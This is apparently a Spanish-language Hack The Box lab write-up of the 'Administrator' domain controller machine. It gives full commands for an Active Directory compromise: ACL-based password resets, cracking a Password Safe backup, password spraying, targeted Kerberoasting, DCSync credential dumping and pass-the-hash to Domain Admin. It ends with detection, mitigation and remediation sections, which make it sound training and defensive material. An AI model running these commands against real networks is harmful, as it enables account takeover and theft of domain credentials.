---
title: "HTB — Administrator"
date: 2026-12-16 14:00:00 -0500
categories: [Writeups, HTB]
tags: [htb, windows, ad, kerberos, bloodhound, acl, bloodyad, ftp, password-safe, kerberoasting, dcsync, privesc]
logo: logo.png
image:
  path: banner.png
  alt: "Administrator — Hack The Box"
description: "Assumed breach en Active Directory: GenericAll y ForceChangePassword hasta un FTP con una base de Password Safe, un spray de las credenciales que guarda, Kerberoast dirigido y DCSync hasta Domain Admin."
---

## Resumen

| Campo | Valor |
| --- | --- |
| Plataforma | Hack The Box |
| SO | Windows (controlador de dominio) |
| Dificultad | Media |
| IP | `<IP_ADMINISTRATOR>` |
| Dominio | `administrator.htb` |
| Técnicas | Assumed breach · BloodHound · GenericAll · ForceChangePassword · FTP · Password Safe (`pwsafe2john`) · Password spraying · Targeted Kerberoast (GenericWrite) · DCSync · Pass-the-hash |

Como en TombWatcher, la máquina empieza con credenciales de un usuario de dominio, `olivia`, y todo el camino es una cadena de permisos de AD mal asignados con un desvío por un fichero olvidado. `olivia` tiene `GenericAll` sobre `michael`, que puede resetear la contraseña de `benjamin`. `benjamin` no entra por WinRM pero sí por FTP, donde hay una copia de seguridad de **Password Safe**. Su contraseña maestra es débil, y dentro hay credenciales de tres usuarios; solo las de `emily` siguen siendo válidas. `emily` tiene `GenericWrite` sobre `ethan` (Kerberoast dirigido) y `ethan` tiene permisos de replicación sobre el dominio: DCSync y hash NT de `Administrator`.

> [!note] Cadena de ataque
> `olivia` → GenericAll → reset de `michael` → ForceChangePassword → reset de `benjamin` → FTP → `Backup.psafe3` → crackear la contraseña maestra → credenciales de `emily` → WinRM (user) → GenericWrite sobre `ethan` → Kerberoast dirigido → DCSync → hash NT de `Administrator` → Domain Admin.

## Reconocimiento

```bash
sudo nmap -p- --min-rate 5000 -sS -Pn -n -oN all-ports.txt <IP_ADMINISTRATOR>
nmap -sCV -p21,53,88,135,139,389,445,464,593,636,3268,3269,5985,9389 -oN services.txt <IP_ADMINISTRATOR>
```

| Puerto | Servicio | Notas |
| --- | --- | --- |
| 21/tcp | FTP | Microsoft ftpd; poco habitual en un DC, apuntarlo |
| 53/tcp | DNS | Simple DNS Plus |
| 88/tcp, 464/tcp | Kerberos / kpasswd | Es un controlador de dominio |
| 135, 593/tcp | MSRPC / RPC over HTTP | |
| 139, 445/tcp | SMB | Firma requerida |
| 389, 636, 3268, 3269/tcp | LDAP / LDAPS / Global Catalog | Dominio `administrator.htb` |
| 5985/tcp | WinRM | |
| 9389/tcp | AD Web Services | |

```bash
echo '<IP_ADMINISTRATOR> administrator.htb dc.administrator.htb' | sudo tee -a /etc/hosts
```

### El reloj va siete horas adelantado

nmap muestra un `clock-skew` de unas **+7 horas**. Para todo lo que use Kerberos (el Kerberoast de más adelante) hay que sincronizar con el DC:

```bash
sudo timedatectl set-ntp off
sudo ntpdate <IP_ADMINISTRATOR>
```

> [!tip] Lo primero en cualquier DC
> Mirar el `clock-skew` en la salida de nmap. Sin sincronizar, las herramientas de Kerberos fallan con `KRB_AP_ERR_SKEW` y el error despista.

## Punto de partida: olivia

HTB nos da las credenciales de `olivia` (`<PASS_OLIVIA>`):

```bash
nxc smb <IP_ADMINISTRATOR> -u olivia -p '<PASS_OLIVIA>'          # [+] válido
nxc winrm <IP_ADMINISTRATOR> -u olivia -p '<PASS_OLIVIA>'        # [+] (Pwn3d!)
nxc ftp <IP_ADMINISTRATOR> -u olivia -p '<PASS_OLIVIA>'          # sin acceso
```

`olivia` entra por WinRM, pero su escritorio no tiene nada. Toca enumerar AD.

### BloodHound

```bash
bloodhound-python -u olivia -p '<PASS_OLIVIA>' -d administrator.htb -ns <IP_ADMINISTRATOR> -c All --zip
```

Marcando a `olivia` como *Owned*, **Outbound Object Control** muestra un único objeto: `GenericAll` sobre `michael`.

![BloodHound: olivia tiene GenericAll sobre michael](bh-olivia-michael.png)

Siguiendo nodo a nodo, la cadena completa queda así:

| Desde | Permiso | Hacia |
| --- | --- | --- |
| `olivia` | GenericAll | `michael` |
| `michael` | ForceChangePassword | `benjamin` |
| `emily` | GenericWrite | `ethan` |
| `ethan` | GetChanges + GetChangesAll (DCSync) | dominio `administrator.htb` |

Entre `benjamin` y `emily` no hay ninguna arista: ese salto no sale de BloodHound, sale de un fichero.

## olivia → michael → benjamin

`GenericAll` sobre un usuario permite, entre otras cosas, resetear su contraseña. `ForceChangePassword` permite exactamente eso. Con bloodyAD son dos comandos:

![BloodHound: michael tiene ForceChangePassword sobre benjamin](bh-michael-benjamin.png)

```bash
bloodyAD --host <IP_ADMINISTRATOR> -d administrator.htb -u olivia -p '<PASS_OLIVIA>' set password michael '<NEW_PASS_MICHAEL>'
# [+] Password changed successfully!

bloodyAD --host <IP_ADMINISTRATOR> -d administrator.htb -u michael -p '<NEW_PASS_MICHAEL>' set password benjamin '<NEW_PASS_BENJAMIN>'
# [+] Password changed successfully!
```

> [!note] Otras opciones con GenericAll
> Sobre un usuario, `GenericAll` también permite un Kerberoast dirigido (poner un SPN) o *shadow credentials* (`msDS-KeyCredentialLink`), que no cambian su contraseña y por tanto se notan menos. En un pentest real conviene preferirlos al reset.

`benjamin` no tiene WinRM, pero el FTP del principio ahora sí responde:

```bash
nxc winrm <IP_ADMINISTRATOR> -u benjamin -p '<NEW_PASS_BENJAMIN>'   # sin acceso
nxc ftp <IP_ADMINISTRATOR> -u benjamin -p '<NEW_PASS_BENJAMIN>'     # [+]
```

## FTP: una base de datos de Password Safe

```bash
ftp <IP_ADMINISTRATOR>
# Name: benjamin
ftp> binary
ftp> ls
# Backup.psafe3
ftp> get Backup.psafe3
```

> [!warning] Modo binario
> Hay que poner `binary` antes del `get`. En modo ASCII el cliente "corrige" los saltos de línea y el fichero llega corrupto: `pwsafe2john` o Password Safe lo rechazan.

`.psafe3` es el formato de [Password Safe](https://pwsafe.org/). La base está cifrada con una contraseña maestra, y John tiene un extractor para ella:

```bash
pwsafe2john Backup.psafe3 > psafe.hash
john psafe.hash --wordlist=/usr/share/wordlists/rockyou.txt
# <PASS_PSAFE>     (Backu)

# Alternativa con hashcat (modo 5200, Password Safe v3)
hashcat -m 5200 Backup.psafe3 /usr/share/wordlists/rockyou.txt
```

Abrimos la base con la contraseña maestra (`pwsafe` en Linux o el cliente de Windows) y hay tres entradas:

![Password Safe con las entradas de alexander, emily y emma](pwsafe.png)

| Usuario | Contraseña |
| --- | --- |
| `alexander` | `<PASS_ALEXANDER>` |
| `emily` | `<PASS_EMILY>` |
| `emma` | `<PASS_EMMA>` |

### Spray cruzado

Las contraseñas de un gestor pueden estar desactualizadas. Lo rápido es probar todas las combinaciones contra SMB y WinRM:

```bash
nxc smb <IP_ADMINISTRATOR> -u users.txt -p passwords.txt --no-bruteforce --continue-on-success
nxc winrm <IP_ADMINISTRATOR> -u users.txt -p passwords.txt --continue-on-success
```

Solo `emily` es válida, y además tiene WinRM:

```bash
evil-winrm -i <IP_ADMINISTRATOR> -u emily -p '<PASS_EMILY>'
```

La flag de usuario está en el escritorio de `emily`.

> [!tip] Rociar con cuidado
> Antes de un spray en un entorno real, mirar la política de bloqueo (`nxc smb ... --pass-pol`). Con `--no-bruteforce` se prueba cada usuario solo con su propia contraseña; sin él, todas contra todos.

## Escalada: de emily a Domain Admin

### emily → ethan: Targeted Kerberoast

![BloodHound: emily tiene GenericWrite sobre ethan](bh-emily-ethan.png)

`GenericWrite` sobre un usuario permite escribir su `servicePrincipalName`. Con un SPN puesto, cualquier usuario del dominio puede pedir un TGS para esa cuenta, cifrado con la clave derivada de su contraseña. `targetedKerberoast.py` pone el SPN, pide el ticket y vuelve a quitarlo:

```bash
python3 targetedKerberoast.py -v -d administrator.htb -u emily -p '<PASS_EMILY>' --dc-ip <IP_ADMINISTRATOR>
# [+] Printing hash for (ethan)
# $krb5tgs$23$*ethan$ADMINISTRATOR.HTB$administrator.htb/ethan*$<HASH_TGS_ETHAN>
```

```bash
hashcat -m 13100 ethan.hash /usr/share/wordlists/rockyou.txt
# o: john ethan.hash --wordlist=/usr/share/wordlists/rockyou.txt
# → <PASS_ETHAN>
```

Si sale `KRB_AP_ERR_SKEW`, falta el `ntpdate` del principio.

### ethan → DCSync

![BloodHound: ethan tiene DCSync sobre el dominio](bh-ethan-dcsync.png)

`ethan` tiene `GetChanges` y `GetChangesAll` sobre el objeto del dominio. Esos dos derechos extendidos son los que usa un DC para replicar con otro, y juntos permiten pedir por DRSUAPI los secretos de cualquier cuenta: eso es **DCSync**. No hace falta ninguna sesión en el DC:

```bash
impacket-secretsdump 'administrator.htb/ethan:<PASS_ETHAN>'@<IP_ADMINISTRATOR> -just-dc-user Administrator
# [*] Using the DRSUAPI method to get NTDS.DIT secrets
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NT_HASH_ADMIN>:::
```

Sin impacket, NetExec hace lo mismo:

```bash
nxc smb <IP_ADMINISTRATOR> -u ethan -p '<PASS_ETHAN>' --ntds --user Administrator
```

Con el hash NT, pass-the-hash por WinRM:

```bash
evil-winrm -i <IP_ADMINISTRATOR> -u Administrator -H <NT_HASH_ADMIN>
```

Somos Administrator del dominio. La flag de root está en el escritorio de `Administrator`.

> [!tip] `-just-dc-user`
> En un pentest basta con el hash de una cuenta privilegiada (o `krbtgt`) para demostrar el impacto. Volcar el NTDS entero significa tener en el portátil los hashes de toda la empresa, y eso también hay que custodiarlo y borrarlo.

## Limpieza

Aquí no se sube nada a la máquina, pero sí se tocan objetos de AD:

- Las contraseñas de `michael` y `benjamin` se resetearon: el cliente debe restablecerlas (no se pueden devolver a las originales).
- Comprobar que `ethan` no conserva el SPN temporal (`targetedKerberoast.py` lo quita al terminar):

  ```powershell
  Get-ADUser ethan -Properties servicePrincipalName
  ```

- En la máquina atacante: borrar `Backup.psafe3`, `psafe.hash`, `ethan.hash`, la salida de `secretsdump` y el zip de BloodHound.
- Volver a activar la sincronización horaria: `sudo timedatectl set-ntp on`.

## Lecciones aprendidas

- **Sincronizar la hora con el DC antes de usar Kerberos.** Aquí eran +7 horas.
- **BloodHound después de cada usuario nuevo**, marcándolo como *Owned*. Pero no todo está en el grafo: el salto de `benjamin` a `emily` es un fichero.
- **Probar cada credencial en todos los servicios** (SMB, WinRM, FTP, LDAP…). `benjamin` parecía inútil hasta que se probó el FTP.
- **FTP en modo binario** para cualquier cosa que no sea texto.
- **Los gestores de contraseñas son un objetivo**: `pwsafe2john`, `keepass2john`, `bitwarden2john`… y una contraseña maestra débil lo abre todo.
- **Spray cruzado con lo que se encuentre.** De tres credenciales guardadas solo una seguía funcionando.
- **GenericWrite/GenericAll sobre un usuario = Kerberoast dirigido** con `targetedKerberoast.py`.
- **GetChanges + GetChangesAll = DCSync**, y DCSync es Domain Admin sin tocar el DC.

## Cadena de ataque

```text
nmap → DC + FTP (21, 53, 88, 389, 445, 3268, 5985, 9389) → administrator.htb
  → clock-skew +7 h → ntpdate contra el DC
  → olivia (credenciales dadas): SMB y WinRM sí, FTP no
  → bloodhound-python -c All
  → olivia GenericAll michael → bloodyAD set password
  → michael ForceChangePassword benjamin → bloodyAD set password
  → benjamin: WinRM no, FTP sí → Backup.psafe3 (modo binario)
  → pwsafe2john + john/hashcat -m 5200 → <PASS_PSAFE>
  → Password Safe: alexander, emily, emma → spray → solo emily válida
  → evil-winrm como emily (user)
  → emily GenericWrite ethan → targetedKerberoast.py → hashcat -m 13100 → <PASS_ETHAN>
  → ethan GetChanges + GetChangesAll → secretsdump -just-dc-user Administrator
  → <NT_HASH_ADMIN> → evil-winrm -H → Domain Admin
```

## Visión defensiva

- **Detección:** resets de contraseña hechos por usuarios que no son del servicio de soporte (evento 4724); inicios de sesión FTP con cuentas de dominio; cambios en `servicePrincipalName` de cuentas de usuario seguidos de una petición de TGS con RC4 para ese SPN (5136 y 4769 con cifrado 0x17); y sobre todo **peticiones de replicación de directorio desde equipos que no son DC** (evento 4662 con los GUID de `DS-Replication-Get-Changes` y `DS-Replication-Get-Changes-All`, o tráfico DRSUAPI desde estaciones). Varios intentos de autenticación fallidos desde el mismo origen con usuarios distintos delatan el spray (4625/4771).
- **Mitigación:** auditar las ACL de AD de forma periódica; que solo los DC (y como mucho Entra Connect) tengan derechos de replicación; no guardar copias de gestores de contraseñas en recursos compartidos; contraseñas maestras largas; dar de baja las credenciales que ya no se usan en lugar de dejarlas en una copia de seguridad.

## Remediación

| Hallazgo | Riesgo | Recomendación |
| --- | --- | --- |
| `olivia` tiene GenericAll sobre `michael` | Alto | Quitar el permiso; revisar todos los ACE de tipo GenericAll/GenericWrite entre usuarios normales |
| `michael` puede resetear la contraseña de `benjamin` (ForceChangePassword) | Alto | Limitar el reset de contraseñas a un grupo de soporte acotado |
| FTP en el controlador de dominio con una copia de Password Safe | Alto | Retirar el FTP del DC; no guardar bases de gestores de contraseñas en recursos compartidos |
| Contraseña maestra de Password Safe en rockyou | Alto | Contraseña maestra larga y única; rotar todas las credenciales que contenía la base |
| Credenciales de `emily` vigentes en la copia | Alto | Rotar las contraseñas expuestas; inventariar y limpiar credenciales antiguas |
| `emily` tiene GenericWrite sobre `ethan` | Alto | Quitar el permiso; contraseñas largas (25+ caracteres) para cuentas susceptibles de Kerberoast; forzar AES y deshabilitar RC4 |
| Contraseña de `ethan` crackeable con rockyou | Alto | Política de contraseñas robusta y comprobación contra listas de contraseñas filtradas |
| `ethan` tiene derechos de replicación (DCSync) | Crítico | Retirar GetChanges/GetChangesAll a cualquier cuenta que no sea un DC; alertar de replicaciones desde equipos que no son DC |
| Pass-the-hash de `Administrator` por WinRM | Alto | Añadir las cuentas privilegiadas a *Protected Users*, usar LAPS y un modelo de niveles (tiering) para administradores |

## Referencias

- [Administrator — Hack The Box](https://app.hackthebox.com/machines/Administrator)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
- [targetedKerberoast](https://github.com/ShutdownRepo/targetedKerberoast)
- [Password Safe](https://pwsafe.org/)
- [Impacket](https://github.com/fortra/impacket)
- [DCSync — The Hacker Recipes](https://www.thehacker.recipes/ad/movement/credentials/dumping/dcsync)
